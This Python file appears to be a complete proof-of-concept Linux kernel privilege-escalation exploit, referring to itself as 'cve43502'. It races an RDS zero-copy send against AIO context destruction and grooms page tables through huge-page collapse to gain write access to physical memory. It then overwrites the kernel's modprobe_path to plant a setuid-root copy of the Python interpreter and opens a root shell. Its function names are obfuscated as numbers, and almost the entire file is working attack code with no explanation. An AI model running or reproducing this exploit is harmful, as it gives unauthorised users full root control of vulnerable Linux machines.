#!/usr/bin/env python3

import ctypes
import errno
import os
import resource
import signal
import socket
import stat
import struct
import sys
import threading
import time

AF_RDS = 21
SOL_RDS = 276
SO_RDS_TRANSPORT = 8
RDS_TRANS_TCP = 2
RDS_CMSG_ZCOPY_COOKIE = 12
SO_ZEROCOPY = 60
MSG_ZEROCOPY = 0x4000000
MSG_DONTWAIT = 0x40
SYS_IO_SETUP = 206
SYS_IO_DESTROY = 207
TIOCSCTTY = 0x540E

PROT_NONE = 0
PROT_READ = 1
PROT_WRITE = 2
MAP_PRIVATE = 0x02
MAP_ANONYMOUS = 0x20
MADV_DONTNEED = 4
MADV_HUGEPAGE = 14
MADV_NOHUGEPAGE = 15
MADV_COLD = 20
MADV_PAGEOUT = 21
MADV_COLLAPSE = 25

PAGE_SIZE = 4096
PMD_SIZE = 2 << 20
PUD_SIZE = 1 << 30
PTE_ENTRIES = PAGE_SIZE // 8
X86_PTE_PRESENT_USER = 0x5
PTE_PFN_MASK = 0x000FFFFFFFFFF000
U64_MASK = 0xFFFFFFFFFFFFFFFF

ORACLE_MEMLOCK_LIMIT = 32 * 1024
ORACLE_MAX_ATTEMPTS = 8

AIO_EVENTS = 32768
AIO_GROOM_PAGES = 32
AIO_GROOM_SIZE = AIO_GROOM_PAGES * PAGE_SIZE
AIO_VICTIM_FILL_BYTE = 0x41
LRU_DRAIN_PAGES = 64
LRU_PAD_PAGES = AIO_GROOM_PAGES - 1
LRU_REFAULT_ROUNDS = 3

RDS_SEND_BUFFER_SIZE = AIO_GROOM_SIZE
RDS_PAYLOAD_SIZE = PAGE_SIZE
RDS_ZCOPY_COOKIE = 1
RDS_DESTINATION_IP = "192.0.2.1"
RDS_DESTINATION_PORT = 40001
SOCKET_SNDBUF_ACCOUNTING_FACTOR = 2
SEND_TIMEOUT_USEC = 250000
SEND_DELAY_NS = 100000
RCU_SETTLE_USEC = 100000

PTE_SEPARATOR_EVENTS = 128
PTE_SEPARATOR_FILL_BYTE = 0xC1
PTE_FIRST_BATCH_CANDIDATES = 32
PTE_SECOND_BATCH_CANDIDATES = 28
PTE_CANDIDATES = PTE_FIRST_BATCH_CANDIDATES + PTE_SECOND_BATCH_CANDIDATES
PTE_SENTINEL_COUNT = 1
PTE_STACK_PAGES = PTE_SENTINEL_COUNT + PTE_CANDIDATES
PTE_RANGE_FILL_BASE = 0x20
PTE_SENTINEL_FILL_BYTE = 0x1F
BRIDGE_SIZE = PTE_STACK_PAGES * PMD_SIZE

PHYS_SCAN_LOW_START = 16 << 20
PHYS_SCAN_LOW_END = 512 << 20
PHYS_SCAN_STEP = PMD_SIZE - PAGE_SIZE

MODPROBE_DEFAULT = "/sbin/modprobe"
MODPROBE_HELPER = "/tmp/.cve43502-mp"
MODPROBE_PATH_CAPACITY = 256
MODPROBE_HELPER_BYTES = MODPROBE_HELPER.encode() + b"\0"
ROOT_SHELL = "/tmp/.cve43502-root"
UNKNOWN_BINARY = "/tmp/.cve43502-unknown"
ROOT_SHELL_FLAG = "POC_ROOT_SHELL"
SCRIPT_PATH = os.path.abspath(__file__)
EXECUTABLE_MODE = 0o755
SETUID_ROOT_MODE = 0o4755

CMSG_LEN = 20
CMSG_SPACE = 24

class SockaddrIn(ctypes.Structure):
    _fields_ = [
        ("sin_family", ctypes.c_ushort),
        ("sin_port", ctypes.c_uint16),
        ("sin_addr", ctypes.c_uint32),
        ("sin_zero", ctypes.c_ubyte * 8),
    ]

class Timeval(ctypes.Structure):
    _fields_ = [
        ("tv_sec", ctypes.c_long),
        ("tv_usec", ctypes.c_long),
    ]

class Iovec(ctypes.Structure):
    _fields_ = [
        ("iov_base", ctypes.c_void_p),
        ("iov_len", ctypes.c_size_t),
    ]

class Msghdr(ctypes.Structure):
    _fields_ = [
        ("msg_name", ctypes.c_void_p),
        ("msg_namelen", ctypes.c_uint32),
        ("msg_iov", ctypes.c_void_p),
        ("msg_iovlen", ctypes.c_size_t),
        ("msg_control", ctypes.c_void_p),
        ("msg_controllen", ctypes.c_size_t),
        ("msg_flags", ctypes.c_int),
    ]

libc = ctypes.CDLL(None, use_errno=True)
libc.mmap.argtypes = [
    ctypes.c_void_p,
    ctypes.c_size_t,
    ctypes.c_int,
    ctypes.c_int,
    ctypes.c_int,
    ctypes.c_long,
]
libc.mmap.restype = ctypes.c_void_p
libc.munmap.argtypes = [ctypes.c_void_p, ctypes.c_size_t]
libc.munmap.restype = ctypes.c_int
libc.mprotect.argtypes = [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_int]
libc.mprotect.restype = ctypes.c_int
libc.madvise.argtypes = [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_int]
libc.madvise.restype = ctypes.c_int
libc.syscall.restype = ctypes.c_long
libc.pthread_self.argtypes = []
libc.pthread_self.restype = ctypes.c_ulong
libc.pthread_kill.argtypes = [ctypes.c_ulong, ctypes.c_int]
libc.pthread_kill.restype = ctypes.c_int
libc.ioctl.argtypes = [ctypes.c_int, ctypes.c_ulong, ctypes.c_ulong]
libc.ioctl.restype = ctypes.c_int
libc.setsockopt.argtypes = [
    ctypes.c_int,
    ctypes.c_int,
    ctypes.c_int,
    ctypes.c_void_p,
    ctypes.c_uint32,
]
libc.setsockopt.restype = ctypes.c_int
libc.getsockopt.argtypes = [
    ctypes.c_int,
    ctypes.c_int,
    ctypes.c_int,
    ctypes.c_void_p,
    ctypes.POINTER(ctypes.c_uint32),
]
libc.getsockopt.restype = ctypes.c_int
libc.bind.argtypes = [ctypes.c_int, ctypes.c_void_p, ctypes.c_uint32]
libc.bind.restype = ctypes.c_int
libc.sendto.argtypes = [
    ctypes.c_int,
    ctypes.c_void_p,
    ctypes.c_size_t,
    ctypes.c_int,
    ctypes.c_void_p,
    ctypes.c_uint32,
]
libc.sendto.restype = ctypes.c_ssize_t
libc.sendmsg.argtypes = [ctypes.c_int, ctypes.c_void_p, ctypes.c_int]
libc.sendmsg.restype = ctypes.c_ssize_t

MAP_FAILED = ctypes.c_void_p(-1).value

victim_aio_context = 0
victim_ring = 0
lru_layout = 0
lru_touch_sink = 0
bridge_base = 0
writable_pte_alias = 0
physical_window = 0
physical_pte_flags = 0
rds_socket = None
sender_cpu = -1
destroyer_cpu = -1

sender_go = None
destroyer_ready = None
destroy_done = False
destroy_errno = 0
sender_tid = 0

def one(condition, message):
    if not condition:
        raise RuntimeError(message)

def two(nr_events):
    context = ctypes.c_ulonglong(0)
    ctypes.set_errno(0)
    result = libc.syscall(
        ctypes.c_long(SYS_IO_SETUP),
        ctypes.c_ulong(nr_events),
        ctypes.byref(context),
    )
    if result != 0:
        raise OSError(ctypes.get_errno(), "io_setup")
    return context.value

def three(context):
    ctypes.set_errno(0)
    result = libc.syscall(
        ctypes.c_long(SYS_IO_DESTROY), ctypes.c_ulong(context)
    )
    return result

def four(length, protection):
    address = libc.mmap(
        None, length, protection, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0
    )
    one(address not in (None, MAP_FAILED, 0), "mmap failed")
    return address

def five(address, length):
    one(libc.munmap(address, length) == 0, "munmap failed")

def six(address, length, protection):
    one(libc.mprotect(address, length, protection) == 0, "mprotect failed")

def seven(address, length, advice):
    one(libc.madvise(address, length, advice) == 0, "madvise failed")

def eight(address, pages):
    global lru_touch_sink
    value = 0
    for page in range(pages):
        value ^= ctypes.c_ubyte.from_address(
            address + page * PAGE_SIZE
        ).value
    lru_touch_sink = value

def nine(ip, port):
    packed_ip = struct.unpack("=I", socket.inet_aton(ip))[0]
    return SockaddrIn(
        sin_family=socket.AF_INET,
        sin_port=socket.htons(port),
        sin_addr=packed_ip,
        sin_zero=(ctypes.c_ubyte * 8)(),
    )

def ten(fd, level, option, value):
    option_value = ctypes.c_int(value)
    one(
        libc.setsockopt(
            fd, level, option, ctypes.byref(option_value),
            ctypes.sizeof(option_value)
        )
        == 0,
        "setsockopt failed",
    )

def eleven(fd, level, option):
    option_value = ctypes.c_int(0)
    option_length = ctypes.c_uint32(ctypes.sizeof(option_value))
    one(
        libc.getsockopt(
            fd, level, option, ctypes.byref(option_value),
            ctypes.byref(option_length)
        )
        == 0,
        "getsockopt failed",
    )
    return option_value.value

def twelve(source, destination):
    sock = socket.socket(AF_RDS, socket.SOCK_SEQPACKET, 0)
    fd = sock.fileno()
    timeout = Timeval(tv_sec=0, tv_usec=SEND_TIMEOUT_USEC)

    ten(fd, SOL_RDS, SO_RDS_TRANSPORT, RDS_TRANS_TCP)
    ten(fd, socket.SOL_SOCKET, socket.SO_SNDBUF,
                   RDS_SEND_BUFFER_SIZE)
    effective = eleven(fd, socket.SOL_SOCKET, socket.SO_SNDBUF)
    one(
        effective == SOCKET_SNDBUF_ACCOUNTING_FACTOR * RDS_SEND_BUFFER_SIZE,
        "unexpected SO_SNDBUF",
    )
    one(
        libc.setsockopt(
            fd, socket.SOL_SOCKET, socket.SO_SNDTIMEO,
            ctypes.byref(timeout), ctypes.sizeof(timeout)
        )
        == 0,
        "setsockopt SO_SNDTIMEO failed",
    )
    ten(fd, socket.SOL_SOCKET, SO_ZEROCOPY, 1)
    one(
        libc.bind(fd, ctypes.byref(source), ctypes.sizeof(source)) == 0,
        "bind failed",
    )

    filler = ctypes.create_string_buffer(
        b"F" * RDS_SEND_BUFFER_SIZE, RDS_SEND_BUFFER_SIZE
    )
    sent = libc.sendto(
        fd,
        ctypes.addressof(filler),
        RDS_SEND_BUFFER_SIZE,
        MSG_DONTWAIT,
        ctypes.byref(destination),
        ctypes.sizeof(destination),
    )
    one(sent == RDS_SEND_BUFFER_SIZE, "RDS queue fill failed")
    return sock

def thirteen():
    header = struct.pack(
        "=QiiI",
        CMSG_LEN,
        SOL_RDS,
        RDS_CMSG_ZCOPY_COOKIE,
        RDS_ZCOPY_COOKIE,
    )
    return ctypes.create_string_buffer(header.ljust(CMSG_SPACE, b"\0"),
                                       CMSG_SPACE)

def fourteen(destination, payload_address, control):
    iov = Iovec(iov_base=payload_address, iov_len=RDS_PAYLOAD_SIZE)
    message = Msghdr()
    message.msg_name = ctypes.addressof(destination)
    message.msg_namelen = ctypes.sizeof(destination)
    message.msg_iov = ctypes.addressof(iov)
    message.msg_iovlen = 1
    message.msg_control = ctypes.addressof(control)
    message.msg_controllen = CMSG_SPACE
    message.msg_flags = 0
    return iov, message

def fifteen():
    try:
        resource.setrlimit(
            resource.RLIMIT_MEMLOCK,
            (ORACLE_MEMLOCK_LIMIT, ORACLE_MEMLOCK_LIMIT),
        )
        source = nine("127.0.0.1", 0)
        destination = nine(
            RDS_DESTINATION_IP, RDS_DESTINATION_PORT
        )
        sock = twelve(source, destination)
        payload = four(PAGE_SIZE, PROT_READ | PROT_WRITE)
        ctypes.memset(payload, ord("A"), PAGE_SIZE)
        control = thirteen()
        iov, message = fourteen(destination, payload, control)

        eagains = 0
        for _ in range(ORACLE_MAX_ATTEMPTS):
            ctypes.set_errno(0)
            sent = libc.sendmsg(
                sock.fileno(),
                ctypes.byref(message),
                MSG_ZEROCOPY | MSG_DONTWAIT,
            )
            error = ctypes.get_errno()
            if sent >= 0:
                return -1
            if error == errno.EAGAIN:
                eagains += 1
                continue
            if error == errno.ENOMEM:
                return 1
            return -1
        return 0 if eagains == ORACLE_MAX_ATTEMPTS else -1
    except Exception:
        return -1

def sixteen():
    child = os.fork()
    if child == 0:
        result = fifteen()
        os._exit(0 if result == 1 else 2 if result == 0 else 1)
    _, status = os.waitpid(child, 0)
    if not os.WIFEXITED(status):
        return -1
    code = os.WEXITSTATUS(status)
    if code == 0:
        return 1
    if code == 2:
        return 0
    return -1

def seventeen(signum, frame):
    del signum, frame

def eighteen():
    global sender_cpu, destroyer_cpu
    allowed = sorted(os.sched_getaffinity(0))
    sender_cpu = -1
    destroyer_cpu = -1
    for cpu in allowed:
        if sender_cpu == -1:
            sender_cpu = cpu
        else:
            destroyer_cpu = sender_cpu
            sender_cpu = cpu
    one(destroyer_cpu != -1, "two CPUs are required")

def nineteen():
    global destroy_done, destroy_errno
    os.sched_setaffinity(0, {destroyer_cpu})
    destroyer_ready.set()
    sender_go.wait()
    start = time.monotonic_ns()
    while time.monotonic_ns() - start < SEND_DELAY_NS:
        pass
    result = three(victim_aio_context)
    destroy_errno = ctypes.get_errno()
    destroy_done = result == 0
    time.sleep(RCU_SETTLE_USEC / 1_000_000)
    libc.pthread_kill(sender_tid, signal.SIGUSR1)

def twenty():
    global lru_layout
    lru_layout = two(AIO_EVENTS)
    eight(lru_layout, LRU_PAD_PAGES + 1)

    for _ in range(LRU_REFAULT_ROUNDS):
        seven(victim_ring + PAGE_SIZE, PAGE_SIZE, MADV_DONTNEED)
        seven(lru_layout, AIO_GROOM_SIZE, MADV_DONTNEED)
        eight(victim_ring + PAGE_SIZE, 1)
        eight(lru_layout, LRU_PAD_PAGES + 1)

    seven(lru_layout + PAGE_SIZE, LRU_PAD_PAGES * PAGE_SIZE, MADV_COLD)
    seven(victim_ring + PAGE_SIZE, PAGE_SIZE, MADV_COLD)
    seven(lru_layout, PAGE_SIZE, MADV_COLD)
    flush = four(PAGE_SIZE, PROT_NONE)
    seven(flush, PAGE_SIZE, MADV_COLD)
    five(flush, PAGE_SIZE)

def twentyone():
    global victim_aio_context, victim_ring
    victim_aio_context = two(AIO_EVENTS)
    victim_ring = victim_aio_context
    for offset in range(0, AIO_GROOM_SIZE, PAGE_SIZE):
        _ = ctypes.c_ubyte.from_address(victim_ring + offset).value
        if offset:
            ctypes.memset(victim_ring + offset, AIO_VICTIM_FILL_BYTE,
                          PAGE_SIZE)

    drain = four(LRU_DRAIN_PAGES * PAGE_SIZE, PROT_READ | PROT_WRITE)
    for page in range(LRU_DRAIN_PAGES):
        ctypes.c_ubyte.from_address(drain + page * PAGE_SIZE).value = page
    five(drain, LRU_DRAIN_PAGES * PAGE_SIZE)
    twenty()

def twentytwo(control):
    global rds_socket, sender_go, destroyer_ready, destroy_done
    global destroy_errno, sender_tid

    twentyone()
    source = nine("127.0.0.1", 0)
    destination = nine(RDS_DESTINATION_IP, RDS_DESTINATION_PORT)
    rds_socket = twelve(source, destination)
    payload = victim_ring + PAGE_SIZE
    iov, message = fourteen(destination, payload, control)

    sender_go = threading.Event()
    destroyer_ready = threading.Event()
    destroy_done = False
    destroy_errno = 0
    sender_tid = libc.pthread_self()
    destroyer = threading.Thread(target=nineteen)
    destroyer.start()
    destroyer_ready.wait()

    sender_go.set()
    ctypes.set_errno(0)
    sent = libc.sendmsg(
        rds_socket.fileno(), ctypes.byref(message), MSG_ZEROCOPY
    )
    saved_errno = ctypes.get_errno()
    done_at_return = destroy_done
    destroyer.join()
    return sent == -1 and saved_errno == errno.EINTR and done_at_return

def twentythree():
    global bridge_base
    reservation = four(2 * PUD_SIZE, PROT_NONE)
    aligned = (reservation + PUD_SIZE - 1) & ~(PUD_SIZE - 1)
    end = reservation + 2 * PUD_SIZE
    if aligned > reservation:
        five(reservation, aligned - reservation)
    if aligned + PUD_SIZE < end:
        five(aligned + PUD_SIZE, end - aligned - PUD_SIZE)
    bridge_base = aligned
    six(bridge_base, BRIDGE_SIZE, PROT_READ)
    seven(bridge_base, BRIDGE_SIZE, MADV_NOHUGEPAGE)
    _ = ctypes.c_ubyte.from_address(bridge_base).value
    seven(bridge_base, PAGE_SIZE, MADV_DONTNEED)

def twentyfour(candidate):
    return bridge_base + (PTE_SENTINEL_COUNT + candidate) * PMD_SIZE

def twentyfive(first, count):
    for candidate in range(first, first + count):
        _ = ctypes.c_ubyte.from_address(twentyfour(candidate)).value

def twentysix():
    ring = two(PTE_SEPARATOR_EVENTS)
    ctypes.memset(ring + PAGE_SIZE, PTE_SEPARATOR_FILL_BYTE, PAGE_SIZE)

def twentyseven(address, fill_byte):
    ctypes.memset(address, fill_byte, PMD_SIZE)
    seven(address, PMD_SIZE, MADV_HUGEPAGE)
    return libc.madvise(address, PMD_SIZE, MADV_COLLAPSE) == 0

def twentyeight():
    collapsed = 0
    six(bridge_base, BRIDGE_SIZE, PROT_READ | PROT_WRITE)
    for candidate in range(1, PTE_CANDIDATES):
        if twentyseven(
            twentyfour(candidate),
            PTE_RANGE_FILL_BASE + candidate,
        ):
            collapsed += 1

    if twentyseven(bridge_base, PTE_SENTINEL_FILL_BYTE):
        collapsed += 1

    if twentyseven(twentyfour(0), PTE_RANGE_FILL_BASE):
        collapsed += 1
    one(collapsed == PTE_STACK_PAGES, "THP collapse failed")

def twentynine():
    seven(lru_layout + LRU_PAD_PAGES * PAGE_SIZE, PAGE_SIZE, MADV_PAGEOUT)

def thirty():
    for page in range(1, LRU_PAD_PAGES):
        address = lru_layout + page * PAGE_SIZE
        raw = ctypes.string_at(address, PAGE_SIZE)
        entries = struct.unpack("<512Q", raw)
        if (entries[0] & X86_PTE_PRESENT_USER) != X86_PTE_PRESENT_USER:
            continue
        first_pfn = entries[0] & PTE_PFN_MASK
        valid = True
        for index in range(1, PTE_ENTRIES):
            if (
                (entries[index] & X86_PTE_PRESENT_USER)
                != X86_PTE_PRESENT_USER
                or (entries[index] & PTE_PFN_MASK)
                != first_pfn + index * PAGE_SIZE
            ):
                valid = False
                break
        if valid:
            return address, entries
    return None, None

def thirtyone():
    global writable_pte_alias, physical_window, physical_pte_flags
    for split in range(PTE_STACK_PAGES):
        candidate = PTE_CANDIDATES - 1 - split
        range_address = (
            twentyfour(candidate) if candidate >= 0 else bridge_base
        )
        six(range_address + PAGE_SIZE, PAGE_SIZE, PROT_READ)
        entry_address, entries = thirty()
        if entry_address is not None:
            writable_pte_alias = entry_address
            physical_window = range_address
            physical_pte_flags = entries[0] & (~PTE_PFN_MASK & U64_MASK)
            return True
    return False

def thirtytwo(path, data, mode):
    try:
        os.unlink(path)
    except FileNotFoundError:
        pass
    fd = os.open(path, os.O_WRONLY | os.O_CREAT | os.O_EXCL, mode)
    try:
        fortythree(fd, data)
        os.fchmod(fd, mode)
    finally:
        os.close(fd)

def thirtythree(source, destination):
    with open(source, "rb") as source_file:
        data = source_file.read()
    thirtytwo(destination, data, EXECUTABLE_MODE)

def thirtyfour():

    thirtythree("/proc/self/exe", ROOT_SHELL)
    with open(SCRIPT_PATH, "rb") as source_file:
        source = source_file.read()
    newline = source.find(b"\n")
    body = source[newline + 1:] if newline >= 0 else source
    shebang = "#!" + sys.executable + "\n"
    thirtytwo(
        MODPROBE_HELPER,
        shebang.encode() + body,
        EXECUTABLE_MODE,
    )
    thirtytwo(UNKNOWN_BINARY, b"\xff\xff\xff\xff", EXECUTABLE_MODE)

def thirtyfive():
    try:
        status = os.stat(ROOT_SHELL)
    except OSError:
        return False
    return (
        stat.S_ISREG(status.st_mode)
        and status.st_uid == 0
        and bool(status.st_mode & stat.S_ISUID)
    )

def thirtysix(expected):
    try:
        with open("/proc/sys/kernel/modprobe", "rb") as proc_file:
            active = proc_file.read().rstrip(b"\r\n")
    except OSError:
        return -1
    return 1 if active == expected.encode() else 0

def thirtyseven():
    try:
        pid = os.posix_spawn(
            UNKNOWN_BINARY, [UNKNOWN_BINARY], os.environ
        )
        os.waitpid(pid, 0)
    except OSError as error:
        if error.errno == errno.ENOEXEC:
            return 0
        return -1
    return 0

def thirtyeight(offset, saved):
    ctypes.memmove(
        physical_window + offset, saved, len(MODPROBE_HELPER_BYTES)
    )

def thirtynine(physical):
    six(physical_window, PMD_SIZE, PROT_NONE)
    six(physical_window, PMD_SIZE, PROT_READ | PROT_WRITE)
    page_table = b"".join(
        struct.pack(
            "<Q",
            ((physical + entry * PAGE_SIZE) & PTE_PFN_MASK)
            | physical_pte_flags,
        )
        for entry in range(PTE_ENTRIES)
    )
    ctypes.memmove(writable_pte_alias, page_table, PAGE_SIZE)

def forty(chunk, start):
    needle = b"/sbin/modprobe\0"
    position = start
    while True:
        found = chunk.find(needle, position)
        if found < 0:
            return None
        if found + MODPROBE_PATH_CAPACITY <= len(chunk):
            tail = chunk[
                found + len(needle):found + MODPROBE_PATH_CAPACITY
            ]
            if not tail.strip(b"\0"):
                return found
        position = found + 1

def fortyone(chunk, offset):
    saved = chunk[offset:offset + len(MODPROBE_HELPER_BYTES)]
    ctypes.memmove(
        physical_window + offset,
        MODPROBE_HELPER_BYTES,
        len(MODPROBE_HELPER_BYTES),
    )
    if thirtysix(MODPROBE_HELPER) != 1:
        thirtyeight(offset, saved)
        return
    if thirtyseven() == -1:
        thirtyeight(offset, saved)
        raise RuntimeError("module trigger failed")
    if thirtyfive():
        thirtyeight(offset, saved)
        if thirtysix(MODPROBE_DEFAULT) != 1:
            raise RuntimeError("failed to restore modprobe_path")
        fortysix()
    thirtyeight(offset, saved)

def fortytwo():
    last = PHYS_SCAN_LOW_END - PMD_SIZE
    physical = PHYS_SCAN_LOW_START
    while True:
        thirtynine(physical)
        chunk = ctypes.string_at(physical_window, PMD_SIZE)
        cursor = 0
        while True:
            offset = forty(chunk, cursor)
            if offset is None:
                break
            fortyone(chunk, offset)
            cursor = offset + 1
        if physical == last:
            break
        physical = min(physical + PHYS_SCAN_STEP, last)
    raise RuntimeError("modprobe_path not found")

def fortythree(fd, data):
    while data:
        written = os.write(fd, data)
        data = data[written:]

def fortyfour(input_fd):
    state = 0
    marker = b"BusyBox v"
    end_marker = b"Enter 'help' for a list of built-in commands."
    pending = bytearray()
    line = bytearray()

    while True:
        try:
            data = os.read(input_fd, 4096)
        except InterruptedError:
            continue
        if not data:
            break
        position = 0
        while position < len(data):
            if state == 3:
                fortythree(1, data[position:])
                break
            character = data[position]
            position += 1
            if state == 0:
                pending.append(character)
                text_start = 0
                while (
                    text_start < len(pending)
                    and pending[text_start] in (10, 13)
                ):
                    text_start += 1
                text = bytes(pending[text_start:])
                if text:
                    prefix = text[:len(marker)]
                    if prefix != marker[:len(prefix)]:
                        fortythree(1, bytes(pending))
                        pending.clear()
                        state = 3
                    elif len(text) >= len(marker):
                        pending.clear()
                        line.clear()
                        state = 1
                if len(pending) >= 128:
                    fortythree(1, bytes(pending))
                    pending.clear()
                    state = 3
            elif state == 1:
                if character == 10:
                    if end_marker in bytes(line):
                        state = 2
                    line.clear()
                elif len(line) < 255:
                    line.append(character)
            else:
                if character in (10, 13):
                    continue
                state = 3
                fortythree(1, bytes([character]) + data[position:])
                position = len(data)
    if pending:
        fortythree(1, bytes(pending))

def fortyfive():
    os.setgid(0)
    os.setuid(0)
    os.environ["PS1"] = "# "

    controlling_tty = -1
    try:
        controlling_tty = os.open(
            "/dev/tty", os.O_RDWR | os.O_NOCTTY | os.O_CLOEXEC
        )
    except OSError:
        try:
            os.setsid()
        except OSError:
            pass
        for path in ("/dev/ttyS0", "/dev/console"):
            try:
                controlling_tty = os.open(
                    path, os.O_RDWR | os.O_NOCTTY | os.O_CLOEXEC
                )
                break
            except OSError:
                controlling_tty = -1
        if controlling_tty != -1:
            libc.ioctl(controlling_tty, TIOCSCTTY, 0)
    if controlling_tty != -1:
        os.close(controlling_tty)

    read_end, write_end = os.pipe()
    sys.stdout.flush()
    sys.stderr.flush()
    filter_pid = os.fork()
    if filter_pid == 0:
        os.close(write_end)
        fortyfour(read_end)
        os._exit(0)
    os.close(read_end)
    os.dup2(write_end, 1)
    os.dup2(write_end, 2)
    if write_end > 2:
        os.close(write_end)
    os.execv("/bin/sh", ["sh", "-i"])

def fortysix():
    print("success!", flush=True)
    environment = os.environ.copy()
    environment[ROOT_SHELL_FLAG] = "1"
    pid = os.posix_spawn(
        ROOT_SHELL, [ROOT_SHELL, SCRIPT_PATH], environment
    )
    os.waitpid(pid, 0)
    while True:
        time.sleep(3600)

def fortyseven():
    os.chown(ROOT_SHELL, 0, 0)
    os.chmod(ROOT_SHELL, SETUID_ROOT_MODE)
    os._exit(0)

def fortyeight():
    control = thirteen()
    signal.signal(signal.SIGUSR1, seventeen)
    eighteen()
    os.sched_setaffinity(0, {sender_cpu})
    twentythree()

    one(
        twentytwo(control),
        "missed the RDS/AIO race window",
    )
    twentyfive(0, PTE_FIRST_BATCH_CANDIDATES)
    twentysix()
    twentyfive(
        PTE_FIRST_BATCH_CANDIDATES, PTE_SECOND_BATCH_CANDIDATES
    )
    twentyeight()
    twentynine()
    one(
        thirtyone(),
        "failed to build the PTE alias",
    )
    one(
        len(MODPROBE_HELPER_BYTES) <= MODPROBE_PATH_CAPACITY,
        "modprobe path is too long",
    )
    thirtyfour()
    fortytwo()

def fortynine():
    if (
        os.path.abspath(sys.argv[0]) == MODPROBE_HELPER
        and os.geteuid() == 0
    ):
        fortyseven()
    if os.environ.get(ROOT_SHELL_FLAG) == "1" and os.geteuid() == 0:
        fortyfive()

    print("testing...", flush=True)
    if sixteen() != 1:
        print("not vulnerable", flush=True)
        return 0
    try:
        fortyeight()
    except Exception:
        return 1
    return 1

if __name__ == "__main__":
    sys.exit(fortynine())
